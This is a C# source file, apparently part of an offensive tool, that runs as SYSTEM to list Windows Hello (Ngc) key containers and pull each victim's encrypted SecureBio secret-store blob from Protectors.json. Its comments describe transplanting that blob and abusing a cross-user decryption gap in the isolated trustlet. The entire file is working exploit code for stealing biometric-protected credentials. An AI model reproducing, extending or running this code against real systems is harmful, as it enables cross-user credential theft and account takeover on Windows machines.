using System;
using System.Collections.Generic;
using System.IO;
using System.Security.Principal;
using System.Text.Json;

namespace PrintForge.Support {

    //  One row per on-disk container — populated by EnumerateAll for the
    //  `info` verb.
    internal sealed class ContainerInfo {
        public Guid   ContainerId;
        public string Sid;
        public string OwnerName;
        public bool   HasSecureBio;
    }

    //  Everything the attacker needs to read off the victim's on-disk
    //  container: identity + the SecureBio SEK ciphertext.  Filesystem
    //  access as SYSTEM against
    //  %WINDIR%\ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc.
    internal sealed class VictimArtefacts {

        static string NgcRoot => Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.Windows),
            @"ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc");

        public Guid   ContainerId { get; private set; }
        public string Sid         { get; private set; }
        public string OwnerName   { get; private set; }
        //  Straight out of Protectors.json → bio.secureBioSecretStore.encryptedCbor.
        //  The trustlet's IUM-DecryptData unwraps this cross-user because the
        //  AAD carries no container binding — that's Gap 1.
        public byte[] SecureBioSecretStoreCbor { get; private set; }

        public static IEnumerable<ContainerInfo> EnumerateAll() {
            using (Impersonation.As("SYSTEM")) {
                if (!Directory.Exists(NgcRoot))
                    yield break;

                foreach (var dir in Directory.EnumerateDirectories(NgcRoot)) {
                    var name = Path.GetFileName(dir);
                    if (!Guid.TryParse(name, out _))
                        continue;

                    ContainerInfo row = null;
                    try {
                        var containerJson = Path.Combine(dir, "Container.json");
                        if (!File.Exists(containerJson))
                            continue;

                        using var containerDoc = JsonDocument.Parse(File.ReadAllText(containerJson));
                        var root = containerDoc.RootElement;
                        var sidStr = GetPropCI(root, "sid").GetString();
                        var idStr  = GetPropCI(root, "id").GetString();

                        var hasBio = false;
                        var protectorsJson = Path.Combine(dir, "Protectors.json");
                        if (File.Exists(protectorsJson)) {
                            using var protectorsDoc = JsonDocument.Parse(File.ReadAllText(protectorsJson));
                            if (TryGetPropCI(protectorsDoc.RootElement, "bio", out var bio)
                                && TryGetPropCI(bio, "secureBioSecretStore", out var sbs)
                                && TryGetPropCI(sbs, "encryptedCbor", out var encCbor)
                                && encCbor.ValueKind == JsonValueKind.String
                                && !string.IsNullOrEmpty(encCbor.GetString()))
                                hasBio = true;
                        }

                        row = new ContainerInfo {
                            ContainerId  = Guid.Parse(idStr),
                            Sid          = sidStr,
                            OwnerName    = ResolveSid(sidStr),
                            HasSecureBio = hasBio,
                        };
                    } catch { }
                    if (row != null)
                        yield return row;
                }
            }
        }

        public static VictimArtefacts LoadFromDisk(Guid containerGuid) {
            using (Impersonation.As("SYSTEM")) {
                var containerPath = Path.Combine(NgcRoot, containerGuid.ToString("B"));
                if (!Directory.Exists(containerPath))
                    throw new DirectoryNotFoundException(
                        $"No container directory found for {containerGuid:B} under {NgcRoot}");

                using var containerDoc = JsonDocument.Parse(
                    File.ReadAllText(Path.Combine(containerPath, "Container.json")));
                var root = containerDoc.RootElement;
                var sidStr = GetPropCI(root, "sid").GetString();

                using var protectorsDoc = JsonDocument.Parse(
                    File.ReadAllText(Path.Combine(containerPath, "Protectors.json")));
                if (!TryGetPropCI(protectorsDoc.RootElement, "bio", out var bio))
                    throw new InvalidOperationException(
                        "Victim container has no 'bio' protector — nothing to transplant.");
                //  Enrolment signal: secureBioSecretStore.encryptedCbor populated.
                var sbs = GetPropCI(bio, "secureBioSecretStore");
                if (!TryGetPropCI(sbs, "encryptedCbor", out var encCbor)
                    || encCbor.ValueKind != JsonValueKind.String
                    || string.IsNullOrEmpty(encCbor.GetString()))
                    throw new InvalidOperationException(
                        $"Container {containerGuid:B} has a bio protector but no SecureBio enrolment.");

                return new VictimArtefacts {
                    ContainerId              = Guid.Parse(GetPropCI(root, "id").GetString()),
                    Sid                      = sidStr,
                    OwnerName                = ResolveSid(sidStr),
                    SecureBioSecretStoreCbor = Convert.FromBase64String(encCbor.GetString()),
                };
            }
        }

        static string ResolveSid(string sidString) {
            try {
                return new SecurityIdentifier(sidString).Translate(typeof(NTAccount)).Value;
            } catch {
                return sidString;
            }
        }

        static JsonElement GetPropCI(JsonElement obj, string name) {
            foreach (var p in obj.EnumerateObject())
                if (string.Equals(p.Name, name, StringComparison.OrdinalIgnoreCase))
                    return p.Value;
            throw new InvalidOperationException($"Property '{name}' not found on JSON object.");
        }

        static bool TryGetPropCI(JsonElement obj, string name, out JsonElement value) {
            foreach (var p in obj.EnumerateObject())
                if (string.Equals(p.Name, name, StringComparison.OrdinalIgnoreCase)) {
                    value = p.Value;
                    return true;
                }
            value = default;
            return false;
        }
    }
}
